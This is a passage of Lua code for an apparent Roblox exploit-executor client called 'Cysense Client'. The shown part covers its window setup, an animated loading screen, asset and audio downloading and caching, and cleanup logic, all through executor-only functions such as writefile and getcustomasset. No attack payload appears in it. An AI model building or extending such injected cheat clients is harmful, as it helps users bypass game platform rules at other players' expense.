Author = "(Unstable SMP FFA) by .fakenoah",

Folder = ASSET_FOLDER,
Theme = "Dark",

Size = UDim2.fromOffset(580, 460),
Transparent = true,

OpenButton = {

Title = "CYSENSE",

Enabled = true,
Draggable = true,

Scale = 0.60,
CornerRadius = UDim.new(0, 18),
StrokeThickness = 2,

Color = ColorSequence.new({

ColorSequenceKeypoint.new(0, GOLD_DARK),
ColorSequenceKeypoint.new(1, GOLD_LIGHT),

}),

},

}

if useImages and Logo ~= "" then
config.Icon = Logo
config.OpenButton.Icon = Logo
end

if useImages and Background ~= "" then
config.Background = Background
config.BackgroundImageTransparency = 0.15
end

return config
end

local function CreateWindow(WindUI)

local success, window = pcall(function()
return WindUI:CreateWindow(BuildWindowConfig(true))
end)

if success and window then
Log("INFO", "window created")
return window
end

Log("WARN", "window with images failed, retrying without them: " .. tostring(window))

success, window = pcall(function()
return WindUI:CreateWindow(BuildWindowConfig(false))
end)

if success and window then
Log("INFO", "window created without images")
return window
end

Log("ERROR", "window creation failed: " .. tostring(window))
return nil
end





local function StartLoadingScreen()





local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local CoreGui = game:GetService("CoreGui")
local SoundService = game:GetService("SoundService")

local LocalPlayer = Players.LocalPlayer
local SharedEnvironment = (type(getgenv) == "function" and getgenv()) or _G

if SharedEnvironment.CysenseLoading then
pcall(function()
SharedEnvironment.CysenseLoading:Destroy()
end)
end





local BASE_URL = BASE_URLS[1]





local AUDIO_FILES = {
Activate = "block-beacon-activate-1.mp3",
Ambient = "block-beacon-ambient-1.mp3",
Deactivate = "block-beacon-deactivate-1.mp3",
}

local ACTIVATE_VOLUME = 0.75
local AMBIENT_VOLUME = 0.28
local DEACTIVATE_VOLUME = 0.7

local GOLD = Color3.fromRGB(255, 190, 45)
local GOLD_LIGHT = Color3.fromRGB(255, 225, 125)
local GOLD_DARK = Color3.fromRGB(155, 95, 8)
local WHITE = Color3.fromRGB(245, 245, 245)
local MUTED = Color3.fromRGB(190, 183, 169)





local function Make(className, properties, parent)
local object = Instance.new(className)
for property, value in pairs(properties or {}) do
object[property] = value
end
object.Parent = parent
return object
end

local function Tween(object, duration, properties, style, direction, repeatCount, reverses)
local info = TweenInfo.new(
duration,
style or Enum.EasingStyle.Quad,
direction or Enum.EasingDirection.Out,
repeatCount or 0,
reverses or false
)
local tween = TweenService:Create(object, info, properties)
tween:Play()
return tween
end


local assetDeadline = os.clock() + 12

local function FetchUrl(url)
if os.clock() > assetDeadline then
error("skipped, slow connection: " .. ShortName(url))
end

local data = DownloadData(url, 5)

if data then
return data
end

error("download failed: " .. ShortName(url))
end

local function EnsureFolders()
if type(makefolder) ~= "function" then
error("Executor filesystem is missing makefolder().")
end

pcall(makefolder, ROOT_FOLDER)
pcall(makefolder, ASSET_FOLDER)
end

local function LoadAsset(fileName)
local uri, why = AssetKit.ensure(fileName)
if not uri then error(tostring(why)) end
return uri
end





local ScreenGui = Make("ScreenGui", {
Name = "CysenseBeaconIntro",
IgnoreGuiInset = true,
ResetOnSpawn = false,
DisplayOrder = 1000000,
ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
}, nil)

local parentSuccess = pcall(function()
ScreenGui.Parent = CoreGui
end)

if not parentSuccess or ScreenGui.Parent == nil then
ScreenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
end

SharedEnvironment.CysenseLoadingGui = ScreenGui
SharedEnvironment.CysenseLoadingAssetsDone = false


local IntroCover = Make("Frame", {
Name = "IntroCover",
BackgroundColor3 = Color3.fromRGB(0, 0, 0),
BackgroundTransparency = 0,
BorderSizePixel = 0,
Size = UDim2.fromScale(1, 1),
ZIndex = 50,
}, ScreenGui)

local Background = Make("ImageLabel", {
Name = "Background",
BackgroundColor3 = Color3.fromRGB(3, 3, 4),
BorderSizePixel = 0,
Size = UDim2.fromScale(1, 1),
Position = UDim2.fromScale(0, 0),
Image = "",
ScaleType = Enum.ScaleType.Crop,
ImageTransparency = 0,
ZIndex = 1,
}, ScreenGui)

local Shade = Make("Frame", {
Name = "Shade",
BackgroundColor3 = Color3.fromRGB(0, 0, 0),
BackgroundTransparency = 0.22,
BorderSizePixel = 0,
Size = UDim2.fromScale(1, 1),
ZIndex = 2,
}, ScreenGui)


local Layout = Make("Frame", {
Name = "Layout",
AnchorPoint = Vector2.new(0.5, 0.5),
Position = UDim2.fromScale(0.5, 0.5),
Size = UDim2.fromOffset(1100, 650),
BackgroundTransparency = 1,
ZIndex = 3,
}, ScreenGui)

local LayoutScale = Make("UIScale", {}, Layout)

local function UpdateScale()
local camera = workspace.CurrentCamera
local viewport = camera and camera.ViewportSize or Vector2.new(1100, 650)
LayoutScale.Scale = math.clamp(math.min(viewport.X / 1100, viewport.Y / 650), 0.32, 1)
end

UpdateScale()

local CameraConnection
if workspace.CurrentCamera then
CameraConnection = workspace.CurrentCamera:GetPropertyChangedSignal("ViewportSize"):Connect(UpdateScale)
end





local BeaconArea = Make("Frame", {
Name = "BeaconArea",
Position = UDim2.fromOffset(20, 30),
Size = UDim2.fromOffset(540, 520),
BackgroundTransparency = 1,
ZIndex = 4,
}, Layout)

local AmbientGlow = Make("Frame", {
Name = "AmbientGlow",
AnchorPoint = Vector2.new(0.5, 0.5),
Position = UDim2.fromScale(0.5, 0.48),
Size = UDim2.fromOffset(380, 380),
BackgroundColor3 = GOLD_DARK,
BackgroundTransparency = 0.88,
BorderSizePixel = 0,
ZIndex = 3,
}, BeaconArea)
Make("UICorner", { CornerRadius = UDim.new(1, 0) }, AmbientGlow)

local GlowGradient = Make("UIGradient", {
Rotation = 90,
Transparency = NumberSequence.new({
NumberSequenceKeypoint.new(0, 0.05),
NumberSequenceKeypoint.new(0.5, 0.45),
NumberSequenceKeypoint.new(1, 1),
}),
}, AmbientGlow)

local Beam = Make("Frame", {
Name = "BeaconBeam",
AnchorPoint = Vector2.new(0.5, 0.5),
Position = UDim2.fromScale(0.5, 0.48),
Size = UDim2.fromOffset(8, 470),
BackgroundColor3 = GOLD_LIGHT,
BackgroundTransparency = 0.48,
BorderSizePixel = 0,
ZIndex = 4,
}, BeaconArea)

Make("UIGradient", {
Rotation = 90,
Transparency = NumberSequence.new({
NumberSequenceKeypoint.new(0, 1),
NumberSequenceKeypoint.new(0.28, 0.25),
NumberSequenceKeypoint.new(0.5, 0.05),
NumberSequenceKeypoint.new(0.72, 0.25),
NumberSequenceKeypoint.new(1, 1),
}),
}, Beam)

local BeamCore = Make("Frame", {
Name = "BeamCore",
AnchorPoint = Vector2.new(0.5, 0.5),
Position = UDim2.fromScale(0.5, 0.48),
Size = UDim2.fromOffset(2, 410),
BackgroundColor3 = Color3.fromRGB(255, 239, 185),
BackgroundTransparency = 0.25,
BorderSizePixel = 0,
ZIndex = 5,
}, BeaconArea)

Make("UIGradient", {
Rotation = 90,
Transparency = NumberSequence.new({
NumberSequenceKeypoint.new(0, 1),
NumberSequenceKeypoint.new(0.35, 0.15),
NumberSequenceKeypoint.new(0.65, 0.15),
NumberSequenceKeypoint.new(1, 1),
}),
}, BeamCore)


local RingContainer = Make("Frame", {
Name = "OrbitRings",
AnchorPoint = Vector2.new(0.5, 0.5),
Position = UDim2.fromScale(0.5, 0.49),
Size = UDim2.fromOffset(390, 210),
BackgroundTransparency = 1,
ZIndex = 6,
}, BeaconArea)

local Ring1 = Make("Frame", {
Name = "Ring1",
AnchorPoint = Vector2.new(0.5, 0.5),
Position = UDim2.fromScale(0.5, 0.5),
Size = UDim2.fromScale(1, 0.42),
BackgroundTransparency = 1,
Rotation = -12,
ZIndex = 6,
}, RingContainer)
Make("UICorner", { CornerRadius = UDim.new(1, 0) }, Ring1)
Make("UIStroke", { Color = GOLD, Thickness = 2, Transparency = 0.28 }, Ring1)

local Ring2 = Make("Frame", {
Name = "Ring2",
AnchorPoint = Vector2.new(0.5, 0.5),
Position = UDim2.fromScale(0.5, 0.5),
Size = UDim2.fromScale(0.84, 0.31),
BackgroundTransparency = 1,
Rotation = 14,
ZIndex = 6,
}, RingContainer)
Make("UICorner", { CornerRadius = UDim.new(1, 0) }, Ring2)
Make("UIStroke", { Color = GOLD_LIGHT, Thickness = 1, Transparency = 0.48 }, Ring2)

local Crown = Make("ImageLabel", {
Name = "BeaconCrown",
AnchorPoint = Vector2.new(0.5, 0.5),
Position = UDim2.fromScale(0.5, 0.46),
Size = UDim2.fromOffset(270, 190),
BackgroundTransparency = 1,
Image = "",
ScaleType = Enum.ScaleType.Fit,
ZIndex = 8,
}, BeaconArea)

local CrownGlow = Make("ImageLabel", {
Name = "CrownGlow",
AnchorPoint = Vector2.new(0.5, 0.5),
Position = UDim2.fromScale(0.5, 0.46),
Size = UDim2.fromOffset(310, 220),
BackgroundTransparency = 1,
Image = "",
ImageColor3 = GOLD_LIGHT,
ImageTransparency = 0.72,
ScaleType = Enum.ScaleType.Fit,
ZIndex = 7,
}, BeaconArea)





local BrandPanel = Make("Frame", {
Name = "BrandPanel",
AnchorPoint = Vector2.new(0, 0.5),
Position = UDim2.fromOffset(610, 285),
Size = UDim2.fromOffset(440, 300),
BackgroundTransparency = 1,
ZIndex = 5,
}, Layout)

local InfoCard = Make("Frame", {
Name = "InformationCard",
Position = UDim2.fromOffset(-18, 0),
Size = UDim2.fromOffset(458, 300),
BackgroundColor3 = Color3.fromRGB(8, 8, 9),
BackgroundTransparency = 0.16,
BorderSizePixel = 0,
ZIndex = 5,
}, BrandPanel)
Make("UICorner", { CornerRadius = UDim.new(0, 13) }, InfoCard)
Make("UIStroke", {
Color = GOLD_DARK,
Thickness = 1.25,
Transparency = 0.32,
}, InfoCard)
Make("UIGradient", {
Rotation = 0,
Color = ColorSequence.new({
ColorSequenceKeypoint.new(0, Color3.fromRGB(18, 15, 9)),
ColorSequenceKeypoint.new(0.55, Color3.fromRGB(8, 8, 9)),
ColorSequenceKeypoint.new(1, Color3.fromRGB(5, 5, 6)),
}),
}, InfoCard)

local CardAccent = Make("Frame", {
Name = "CardAccent",
Position = UDim2.fromOffset(0, 24),
Size = UDim2.fromOffset(3, 252),
BackgroundColor3 = GOLD,
BorderSizePixel = 0,
ZIndex = 6,
}, InfoCard)
Make("UICorner", { CornerRadius = UDim.new(1, 0) }, CardAccent)

local InfoEyebrow = Make("TextLabel", {
Name = "InfoEyebrow",
Position = UDim2.fromOffset(22, 17),
Size = UDim2.fromOffset(390, 18),
BackgroundTransparency = 1,
Font = Enum.Font.GothamBold,
Text = "C Y S E N S E   / /   C L I E N T",
TextColor3 = GOLD,
TextSize = 11,
TextXAlignment = Enum.TextXAlignment.Left,
ZIndex = 7,
}, InfoCard)

local InfoDivider = Make("Frame", {
Name = "InfoDivider",
Position = UDim2.fromOffset(22, 42),
Size = UDim2.fromOffset(392, 1),
BackgroundColor3 = GOLD_DARK,
BackgroundTransparency = 0.38,
BorderSizePixel = 0,
ZIndex = 6,
}, InfoCard)

local Logo = Make("ImageLabel", {
Name = "CysenseClientText",
Position = UDim2.fromOffset(22, 48),
Size = UDim2.fromOffset(390, 135),
BackgroundTransparency = 1,
Image = "",
ScaleType = Enum.ScaleType.Fit,
ZIndex = 6,
}, BrandPanel)

local Description = Make("TextLabel", {
Name = "Description",
Position = UDim2.fromOffset(24, 188),
Size = UDim2.fromOffset(390, 48),
BackgroundTransparency = 1,
Font = Enum.Font.Gotham,
Text = "A refined experience.\nBuilt beyond the ordinary.",
TextColor3 = MUTED,
TextSize = 19,
TextWrapped = true,
TextXAlignment = Enum.TextXAlignment.Left,
TextYAlignment = Enum.TextYAlignment.Center,
ZIndex = 6,
}, BrandPanel)

local StatusText = Make("TextLabel", {
Name = "StatusText",
Position = UDim2.fromOffset(24, 251),
Size = UDim2.fromOffset(390, 25),
BackgroundTransparency = 1,
Font = Enum.Font.GothamMedium,
Text = "Awakening Cysense...",
TextColor3 = GOLD_LIGHT,
TextSize = 16,
TextXAlignment = Enum.TextXAlignment.Left,
TextYAlignment = Enum.TextYAlignment.Center,
ZIndex = 6,
}, BrandPanel)





local ProgressArea = Make("Frame", {
Name = "ProgressArea",
AnchorPoint = Vector2.new(0.5, 1),
Position = UDim2.new(0.5, 0, 1, -34),
Size = UDim2.fromOffset(980, 78),
BackgroundTransparency = 1,
ZIndex = 8,
}, Layout)

local BarOuter = Make("Frame", {
Name = "ProgressBarOuter",
Position = UDim2.fromOffset(0, 0),
Size = UDim2.new(1, 0, 0, 18),
BackgroundColor3 = Color3.fromRGB(5, 5, 5),
BackgroundTransparency = 0.18,
BorderSizePixel = 0,
ClipsDescendants = true,
ZIndex = 8,
}, ProgressArea)
Make("UICorner", { CornerRadius = UDim.new(1, 0) }, BarOuter)
Make("UIStroke", { Color = GOLD, Thickness = 1.6, Transparency = 0.12 }, BarOuter)

local BarFill = Make("Frame", {
Name = "ProgressFill",
Size = UDim2.fromScale(0, 1),
BackgroundColor3 = GOLD,
BorderSizePixel = 0,
ZIndex = 9,
}, BarOuter)
Make("UICorner", { CornerRadius = UDim.new(1, 0) }, BarFill)
Make("UIGradient", {
Color = ColorSequence.new({
ColorSequenceKeypoint.new(0, GOLD_DARK),
ColorSequenceKeypoint.new(0.5, GOLD),
ColorSequenceKeypoint.new(1, GOLD_LIGHT),
}),
}, BarFill)

local ProgressText = Make("TextLabel", {
Name = "ProgressPercentage",
AnchorPoint = Vector2.new(0.5, 0),
Position = UDim2.new(0.5, 0, 0, 25),
Size = UDim2.fromOffset(150, 20),
BackgroundTransparency = 1,
Font = Enum.Font.GothamBold,
Text = "0%",
TextColor3 = WHITE,
TextSize = 14,
TextXAlignment = Enum.TextXAlignment.Center,
ZIndex = 9,
}, ProgressArea)

local Tagline = Make("TextLabel", {
Name = "Tagline",
AnchorPoint = Vector2.new(0.5, 0),
Position = UDim2.new(0.5, 0, 0, 49),
Size = UDim2.fromOffset(500, 20),
BackgroundTransparency = 1,
Font = Enum.Font.GothamMedium,
Text = "B E Y O N D   T H E   O R D I N A R Y",
TextColor3 = GOLD,
TextSize = 13,
TextXAlignment = Enum.TextXAlignment.Center,
ZIndex = 9,
}, ProgressArea)





Crown.ImageTransparency = 1
CrownGlow.ImageTransparency = 1
Logo.ImageTransparency = 1
Description.TextTransparency = 1
StatusText.TextTransparency = 1
InfoEyebrow.TextTransparency = 1
InfoDivider.BackgroundTransparency = 1
InfoCard.BackgroundTransparency = 1
CardAccent.BackgroundTransparency = 1
Beam.BackgroundTransparency = 1
BeamCore.BackgroundTransparency = 1
Ring1.Visible = false
Ring2.Visible = false
AmbientGlow.BackgroundTransparency = 1
ProgressArea.Visible = false
BrandPanel.Position = UDim2.fromOffset(650, 285)
Crown.Position = UDim2.fromScale(0.5, 0.53)
Crown.Size = UDim2.fromOffset(205, 145)





local AudioSounds = {}

local function LoadAudioAsset(fileName)
if type(writefile) ~= "function" then
error("Executor filesystem is missing writefile().")
end

local customAssetFunction = getcustomasset or getsynasset
if type(customAssetFunction) ~= "function" then
error("Executor is missing getcustomasset() / getsynasset().")
end

pcall(function()
if type(makefolder) == "function" then
makefolder(ROOT_FOLDER)
makefolder(ASSET_FOLDER)
end
end)

local filePath = ASSET_FOLDER .. "/" .. fileName
local exists = false

if type(isfile) == "function" then
local ok, result = pcall(isfile, filePath)
exists = ok and result == true
elseif type(readfile) == "function" then
local ok = pcall(readfile, filePath)
exists = ok
end

if exists and type(readfile) == "function" then
local readOk, cached = pcall(readfile, filePath)
local valid = readOk and type(cached) == "string" and #cached > 1000
and (cached:sub(1, 3) == "ID3" or cached:byte(1) == 255)
if not valid then exists = false end
end

if not exists then
local audioData = FetchUrl(BASE_URL .. fileName)
if type(audioData) ~= "string" or #audioData < 1000 then
error("Downloaded audio file is empty or incomplete: " .. fileName)
end
writefile(filePath, audioData)
end

local ok, assetUri = pcall(customAssetFunction, filePath)
if not ok or type(assetUri) ~= "string" then
error("Could not register local audio asset: " .. fileName)
end

return assetUri
end

local function CreateAudio(name, fileName, volume, looped)
local ok, assetUri = pcall(LoadAudioAsset, fileName)
if not ok then
warn("[Cysense Loading] Could not load " .. fileName .. ": " .. tostring(assetUri))
Log("WARN", "loading screen sound " .. fileName .. " failed: " .. tostring(assetUri))
return nil
end

local sound = Make("Sound", {
Name = "Cysense" .. name .. "Sound",
SoundId = assetUri,
Volume = volume,
Looped = looped == true,
}, SoundService)

AudioSounds[name] = sound
return sound
end

local ActivateSound = CreateAudio("Activate", AUDIO_FILES.Activate, ACTIVATE_VOLUME, false)
local AmbientSound = CreateAudio("Ambient", AUDIO_FILES.Ambient, AMBIENT_VOLUME, true)
local DeactivateSound = CreateAudio("Deactivate", AUDIO_FILES.Deactivate, DEACTIVATE_VOLUME, false)

local function PlaySound(sound)
if sound and sound.Parent then
pcall(function()
sound:Play()
end)
end
end

local function StopSound(sound)
if sound and sound.Parent then
pcall(function()
sound:Stop()
end)
end
end



PlaySound(AmbientSound)





local Loading = {}
local IsDestroyed = false
local IsFinishing = false
local CurrentProgress = 0
local ActiveTweens = {}
local ParticleTasksRunning = true

local function TrackTween(tween)
table.insert(ActiveTweens, tween)
return tween
end

function Loading:SetStatus(message)
if IsDestroyed then
return
end
StatusText.Text = tostring(message or "Loading...")
end

function Loading:SetProgress(value, message)
if IsDestroyed or IsFinishing then
return
end

value = math.clamp(tonumber(value) or 0, CurrentProgress, 100)
CurrentProgress = value

if message then
self:SetStatus(message)
end

ProgressText.Text = string.format("%d%%", math.floor(value + 0.5))

local duration = math.clamp(math.abs(value / 100 - BarFill.Size.X.Scale) * 0.9, 0.15, 0.65)
TrackTween(Tween(
BarFill,
duration,
{ Size = UDim2.fromScale(value / 100, 1) },
Enum.EasingStyle.Quint,
Enum.EasingDirection.Out
))
end

Loading.UpdateProgress = Loading.SetProgress






TrackTween(Tween(Crown, 2.5, {
Position = UDim2.fromScale(0.5, 0.475),
}, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true))

TrackTween(Tween(CrownGlow, 2.1, {
ImageTransparency = 0.78,
Size = UDim2.fromOffset(355, 245),
}, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true))

TrackTween(Tween(Beam, 2.0, {
BackgroundTransparency = 0.66,
Size = UDim2.fromOffset(17, 515),
}, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true))

TrackTween(Tween(BeamCore, 1.8, {
BackgroundTransparency = 0.48,
}, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true))

TrackTween(Tween(Ring1, 12, {
Rotation = 348,
}, Enum.EasingStyle.Linear, Enum.EasingDirection.InOut, -1, false))

TrackTween(Tween(Ring2, 16, {
Rotation = -346,
}, Enum.EasingStyle.Linear, Enum.EasingDirection.InOut, -1, false))

TrackTween(Tween(AmbientGlow, 3.1, {
BackgroundTransparency = 0.91,
Size = UDim2.fromOffset(445, 445),
}, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true))

local CardSweep = Make("Frame", {
Name = "CardLightSweep",
Position = UDim2.fromOffset(-100, 0),
Size = UDim2.fromOffset(70, 300),
BackgroundColor3 = GOLD_LIGHT,
BackgroundTransparency = 0.92,
BorderSizePixel = 0,
ZIndex = 8,
Rotation = 12,
}, InfoCard)

Make("UIGradient", {
Rotation = 0,
Transparency = NumberSequence.new({
NumberSequenceKeypoint.new(0, 1),
NumberSequenceKeypoint.new(0.5, 0.1),
NumberSequenceKeypoint.new(1, 1),
}),
}, CardSweep)

task.spawn(function()
while not IsDestroyed and not IsFinishing do
CardSweep.Position = UDim2.fromOffset(-100, 0)
local sweep = Tween(CardSweep, 3.8, {
Position = UDim2.fromOffset(490, 0),
}, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut)
sweep.Completed:Wait()
task.wait(1.2)
end
end)

local ParticleFolder = Make("Folder", {
Name = "BeaconParticles",
}, BeaconArea)

task.spawn(function()
while ParticleTasksRunning and not IsDestroyed do
local x = math.random(65, 475)
local y = math.random(280, 500)
local size = math.random(2, 5)

local particle = Make("Frame", {
Name = "GoldParticle",
AnchorPoint = Vector2.new(0.5, 0.5),
Position = UDim2.fromOffset(x, y),
Size = UDim2.fromOffset(size, size),
BackgroundColor3 = GOLD_LIGHT,
BackgroundTransparency = 0.12,
BorderSizePixel = 0,
ZIndex = 7,
}, ParticleFolder)

Make("UICorner", {
CornerRadius = UDim.new(1, 0),
}, particle)

Tween(particle, math.random(22, 40) / 10, {
Position = UDim2.fromOffset(x + math.random(-32, 32), y - math.random(110, 210)),
BackgroundTransparency = 1,
Size = UDim2.fromOffset(1, 1),
}, Enum.EasingStyle.Sine, Enum.EasingDirection.Out)

task.delay(4.5, function()
if particle and particle.Parent then
particle:Destroy()
end
end)

task.wait(0.22)
end
end)





local function ApplyAsset(fileName, imageLabel, status)
Loading:SetStatus(status)

local ok, assetUri = pcall(LoadAsset, fileName)
if ok then
imageLabel.Image = assetUri
return true
end

warn("[Cysense Loading] Failed to load " .. fileName .. ": " .. tostring(assetUri))
Log("WARN", "loading screen asset " .. fileName .. " failed: " .. tostring(assetUri))
Loading:SetStatus("Asset unavailable: " .. fileName)
return false
end

Loading:SetProgress(3, "Preparing Cysense beacon...")

local folderReady, folderError = pcall(EnsureFolders)
if not folderReady then
warn("[Cysense Loading] " .. tostring(folderError))
end


task.spawn(function()
ApplyAsset("background.png", Background, "Loading atmosphere...")
Loading:SetProgress(18, "Loading atmosphere...")

ApplyAsset("cysensecrown.png", Crown, "Awakening the beacon...")
Loading:SetProgress(38, "Awakening the beacon...")


CrownGlow.Image = Crown.Image

if not ApplyAsset("CysenseclientText.png", Logo, "Loading Cysense identity...") then
ApplyAsset("CysenseClient.png", Logo, "Loading Cysense identity...")
end
Loading:SetProgress(58, "Cysense identity ready")

Loading:SetProgress(65, "Preparing Cysense interface...")
SharedEnvironment.CysenseLoadingAssetsDone = true
end)





task.spawn(function()
if IsDestroyed then
return
end

task.wait(0.35)
if IsDestroyed then
return
end

Tween(IntroCover, 1.05, {
BackgroundTransparency = 1,
}, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)

Tween(AmbientGlow, 1.2, {
BackgroundTransparency = 0.91,
}, Enum.EasingStyle.Sine, Enum.EasingDirection.Out)

Tween(Beam, 1.0, {
BackgroundTransparency = 0.68,
}, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)

Tween(BeamCore, 1.0, {
BackgroundTransparency = 0.5,
}, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)

Ring1.Visible = true
Ring2.Visible = true

Tween(Crown, 1.05, {
ImageTransparency = 0,
Position = UDim2.fromScale(0.5, 0.46),
Size = UDim2.fromOffset(270, 190),
}, Enum.EasingStyle.Back, Enum.EasingDirection.Out)

Tween(CrownGlow, 1.15, {
ImageTransparency = 0.8,
}, Enum.EasingStyle.Sine, Enum.EasingDirection.Out)

PlaySound(ActivateSound)

task.wait(0.55)
if IsDestroyed then
return
end

Tween(BrandPanel, 0.85, {
Position = UDim2.fromOffset(610, 285),
}, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)

Tween(InfoCard, 0.75, {
BackgroundTransparency = 0.16,
}, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)

Tween(CardAccent, 0.7, {
BackgroundTransparency = 0,
})

Tween(InfoEyebrow, 0.7, {
TextTransparency = 0,
})

Tween(InfoDivider, 0.7, {
BackgroundTransparency = 0.38,
})

Tween(Logo, 0.95, {
ImageTransparency = 0,
}, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)

task.wait(0.28)
if IsDestroyed then
return
end

Tween(Description, 0.65, {
TextTransparency = 0,
})

Tween(StatusText, 0.65, {
TextTransparency = 0,
})

ProgressArea.Visible = true
ProgressArea.Position = UDim2.new(0.5, 0, 1, 35)
Tween(ProgressArea, 0.75, {
Position = UDim2.new(0.5, 0, 1, -34),
}, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
end)





function Loading:Destroy()
if IsDestroyed then
return
end

IsDestroyed = true
ParticleTasksRunning = false

for _, tween in ipairs(ActiveTweens) do
pcall(function()
tween:Cancel()
end)
end

if CameraConnection then
CameraConnection:Disconnect()
CameraConnection = nil
end

for _, sound in pairs(AudioSounds) do
pcall(function()
sound:Stop()
sound:Destroy()
end)
end
table.clear(AudioSounds)

if ScreenGui then
ScreenGui:Destroy()
end

if SharedEnvironment.CysenseLoading == self then
SharedEnvironment.CysenseLoading = nil
end
end

function Loading:Finish()
if IsDestroyed or IsFinishing then
return
end

IsFinishing = true
self:SetStatus("Cysense Client ready")
ProgressText.Text = "100%"

StopSound(AmbientSound)
PlaySound(DeactivateSound)

Tween(BarFill, 0.45, {
Size = UDim2.fromScale(1, 1),
}, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)

task.wait(0.55)

if IsDestroyed then
return
end

ParticleTasksRunning = false



Tween(Beam, 0.35, {
BackgroundTransparency = 0.05,
Size = UDim2.fromOffset(30, 560),
}, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)

Tween(BeamCore, 0.35, {
BackgroundTransparency = 0,
}, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)

Tween(Crown, 0.55, {
Size = UDim2.fromOffset(220, 155),
ImageTransparency = 0,
}, Enum.EasingStyle.Back, Enum.EasingDirection.In)

Tween(Logo, 0.55, {
ImageTransparency = 1,
Size = UDim2.fromOffset(390, 140),
}, Enum.EasingStyle.Quad, Enum.EasingDirection.In)

Tween(Description, 0.35, {
TextTransparency = 1,
})

Tween(InfoEyebrow, 0.35, {
TextTransparency = 1,
})

Tween(InfoDivider, 0.35, {
BackgroundTransparency = 1,
})

Tween(InfoCard, 0.35, {
BackgroundTransparency = 1,
})

Tween(CardAccent, 0.35, {
BackgroundTransparency = 1,
})

Tween(StatusText, 0.35, {
TextTransparency = 1,
})

Tween(ProgressArea, 0.4, {
Position = UDim2.new(0.5, 0, 1, 35),
}, Enum.EasingStyle.Quad, Enum.EasingDirection.In)

task.wait(0.45)

for _, object in ipairs(ScreenGui:GetDescendants()) do
if object:IsA("TextLabel") then
Tween(object, 0.35, { TextTransparency = 1 })
elseif object:IsA("ImageLabel") then
Tween(object, 0.35, {
ImageTransparency = 1,
BackgroundTransparency = 1,
})
elseif object:IsA("Frame") then
Tween(object, 0.35, {
BackgroundTransparency = 1,
})
elseif object:IsA("UIStroke") then
Tween(object, 0.35, {
Transparency = 1,
})
end
end

Tween(Shade, 0.45, {
BackgroundTransparency = 0,
})

task.wait(0.5)


local soundWait = 0
while DeactivateSound and DeactivateSound.Parent and DeactivateSound.IsPlaying and soundWait < 6 do
task.wait(0.1)
soundWait = soundWait + 0.1
end

self:Destroy()
end

SharedEnvironment.CysenseLoading = Loading

end





local NametagCleanup = nil

local function CleanupCurrentExecution()

logAlive = false

if NametagCleanup then
pcall(NametagCleanup)
NametagCleanup = nil
end

if env.CysenseWindow then
pcall(function()
env.CysenseWindow:Destroy()
end)
env.CysenseWindow = nil
end

if logGui then
pcall(function()
logGui:Destroy()
end)
end

if env.CysenseLoading then
pcall(function()
env.CysenseLoading:Destroy()
end)
end

end

local function CleanupPreviousExecution()

if type(env.CysenseClientCleanup) == "function" then
Log("INFO", "cleaning up the previous run")
pcall(env.CysenseClientCleanup)
end

env.CysenseClientCleanup = nil

if PlayerGui then

for _, object in ipairs(PlayerGui:GetChildren()) do

if object.Name == "CysenseOwnerTag" then
object:Destroy()
end

end

end

end





local function Main()

SetStage("waiting for the game")
LogCapabilities()

if not game:IsLoaded() then
Log("INFO", "the game is still loading, waiting")
game.Loaded:Wait()
end

PlayerGui = LocalPlayer:WaitForChild("PlayerGui", 15)

if not PlayerGui then
finished = true
Fail("PlayerGui not found")
return
end

SetStage("cleaning previous run")

if type(env.CysenseClientUnload) == "function" then
Log("INFO", "unloading the previous client")
pcall(env.CysenseClientUnload)
end

CleanupPreviousExecution()

SetStage("preparing folders")

local rootOk = EnsureFolder(ROOT_FOLDER)
local assetOk = EnsureFolder(ASSET_FOLDER)
local songOk = EnsureFolder(SONG_FOLDER)

logFileReady = false
Log("INFO", "folders: root=" .. tostring(rootOk) .. " assets=" .. tostring(assetOk) .. " songs=" .. tostring(songOk))

pcall(MigrateLegacyFiles)

if not IsFile(CONFIG_PATH) and type(writefile) == "function" then
pcall(writefile, CONFIG_PATH, "{}")
end

SetStage("loading screen")

local loadingSuccess, loadingError = pcall(StartLoadingScreen)

if not loadingSuccess then
Log("WARN", "loading screen failed: " .. tostring(loadingError))
if env.CysenseLoadingGui then
pcall(function()
env.CysenseLoadingGui:Destroy()
end)
env.CysenseLoadingGui = nil
end
else
local waited = 0
while env.CysenseLoadingAssetsDone == false and waited < 15 do
task.wait(0.1)
waited = waited + 0.1
end
end

local function LoadProgress(value, text)
local loading = env.CysenseLoading
if loading then
pcall(loading.SetProgress, loading, value, text)
end
end

SetStage("loading assets")
LoadAllAssets()

-- self-test: is each file on disk, what format is it really, and does Roblox accept it as an image
do
local tests = {
{"Background", "background.png", Background},
{"Logo", "CysenseClient.png", Logo},
{"Community", "community.png", Community},
{"Crown", "cysensecrown.png", CrownAsset},
{"LoadingText", "CysenseclientText.png", ""},
}
for _, t in ipairs(tests) do
local key, fileName, uri = t[1], t[2], t[3]
local path = ASSET_FOLDER .. "/" .. fileName
local exists = IsFile(path)
local size, kind = 0, "missing"
if exists and type(readfile) == "function" then
local okRead, data = pcall(readfile, path)
if okRead and type(data) == "string" then
size = #data
if data:sub(1, 8) == PNG_HEADER then
kind = "PNG"
elseif data:sub(1, 3) == "\255\216\255" then
kind = "JPEG"
else
kind = "UNKNOWN start=" .. (data:sub(1, 12):gsub("%c", "?"))
end
end
end
if (uri == nil or uri == "") and exists then uri = GetCustomAsset(path) or "" end
local loaded = "n/a"
if uri ~= "" then
local okLoad, res = pcall(function()
local img = Instance.new("ImageLabel")
img.Image = uri
